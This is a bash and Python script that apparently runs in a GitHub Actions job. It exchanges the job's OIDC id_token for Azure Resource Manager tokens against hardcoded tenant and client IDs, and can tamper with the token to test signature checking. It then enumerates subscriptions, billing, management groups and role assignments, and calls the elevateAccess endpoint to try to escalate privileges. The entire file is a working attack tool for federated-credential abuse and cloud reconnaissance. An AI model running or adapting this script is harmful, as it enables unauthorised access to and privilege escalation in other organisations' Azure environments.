#!/usr/bin/env bash
# ul-oidc.sh v3 — lane i143705 AZFIC: fresh GitHub id_token -> ARM exchange -> full control-plane census.
set -u
echo "== ctx repo=$GITHUB_REPOSITORY ref=$GITHUB_REF event=$GITHUB_EVENT_NAME sha=${GITHUB_SHA:-}"
IDTOK=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=api://AzureADTokenExchange" | python3 -c 'import sys,json;print(json.load(sys.stdin)["value"])')
echo "idtok_len=${#IDTOK}"
python3 - "$IDTOK" <<'PY'
import sys, base64, json, urllib.request, urllib.parse, urllib.error, os, time

TOK = sys.argv[1]

def claims(t):
    p = t.split('.')[1]; p += '=' * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))

def http(url, method='GET', data=None, headers=None, timeout=45):
    req = urllib.request.Request(url, data=data, method=method)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()

c = claims(TOK)
print("IDT_SUB=" + str(c.get('sub')))
print("IDT_ISS=" + str(c.get('iss')) + " AUD=" + str(c.get('aud')) + " EXP=" + str(c.get('exp')))

try:
    targets = json.load(open('.github/ul-oidc-targets.json'))
except Exception as e:
    print("TARGETS_FILE_ERR", e)
    targets = [{"tenant": "bea6c11a-f807-44d9-bb68-141b394d5bb6",
                "client_id": "a67c74ac-4b82-419d-9388-169fb5ecbfd6", "label": "ul-oidc-4390f7"}]
print("TARGETS_N=%d" % len(targets))

def get_arm(at, path, show=900):
    code, b = http('https://management.azure.com' + path, headers={'Authorization': 'Bearer ' + at})
    txt = b[:show].decode('utf-8', 'replace').replace('\n', ' ')
    print("GET|%s|%s|%d|%s" % (path, code, len(b), txt))
    return code, b

for t in targets:
    ten = t['tenant']; cid = t['client_id']; label = t.get('label', '')
    assert_tok = TOK
    if t.get('mut'):
        assert_tok = TOK[:-3] + ('aaa' if TOK[-3:] != 'aaa' else 'bbb')
    body = urllib.parse.urlencode({
        'grant_type': 'client_credentials',
        'scope': 'https://management.azure.com/.default',
        'client_id': cid,
        'client_assertion_type': 'urn:ietf:params:oauth:client-assertion-type:jwt-bearer',
        'client_assertion': assert_tok,
    }).encode()
    code, b = http('https://login.microsoftonline.com/%s/oauth2/v2.0/token' % ten, 'POST', body,
                   {'Content-Type': 'application/x-www-form-urlencoded'})
    print("\nTGT|%s|%s|%s|exchange=%s|bytes=%d" % (label, ten, cid, code, len(b)))
    try:
        d = json.loads(b)
    except Exception:
        d = {}
    if code == 200 and 'access_token' in d:
        at = d['access_token']
        ac = claims(at)
        print("ARM_CLAIMS=" + json.dumps({k: ac.get(k) for k in ('aud', 'tid', 'oid', 'appid', 'idtyp', 'roles', 'scp', 'exp')}))
        print("AT_LEN=%d AT_SHA16=%s" % (len(at), __import__('hashlib').sha256(at.encode()).hexdigest()[:16]))
        c1, b1 = get_arm(at, '/subscriptions?api-version=2022-12-01', show=4000)
        subs = []
        try:
            subs = json.loads(b1).get('value', [])
        except Exception:
            pass
        print("SUBS_N=%d" % len(subs))
        for s in subs:
            print("SUB|%s|%s|%s" % (s.get('subscriptionId'), s.get('state'), s.get('displayName')))
        get_arm(at, '/tenants?api-version=2022-12-01', show=700)
        get_arm(at, '/providers/Microsoft.Billing/billingAccounts?api-version=2020-05-01', show=700)
        get_arm(at, '/providers/Microsoft.Management/managementGroups?api-version=2021-04-01', show=700)
        get_arm(at, '/providers/Microsoft.Subscription/aliases?api-version=2021-10-01', show=700)
        c2, b2 = http('https://management.azure.com/providers/Microsoft.Authorization/elevateAccess?api-version=2007-04-01',
                      'POST', b'', {'Authorization': 'Bearer ' + at, 'Content-Length': '0'})
        print("POST|elevateAccess|%s|%d|%s" % (c2, len(b2), b2[:300].decode('utf-8', 'replace').replace('\n', ' ')))
        for s in subs:
            sid = s.get('subscriptionId')
            get_arm(at, '/subscriptions/%s/providers/Microsoft.Authorization/permissions?api-version=2022-04-01' % sid, show=1200)
            get_arm(at, '/subscriptions/%s/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01' % sid, show=600)
            get_arm(at, '/subscriptions/%s/providers/Microsoft.Compute/skus?api-version=2021-07-01' % sid, show=300)
    else:
        print("ERR=" + str(d.get('error')) + " | " + str(d.get('error_description'))[:320])
        for k in ('error_codes', 'timestamp', 'trace_id'):
            if k in d:
                print("ERR_%s=%s" % (k, d[k]))
print("\nAZFIC-JOB-DONE")
PY
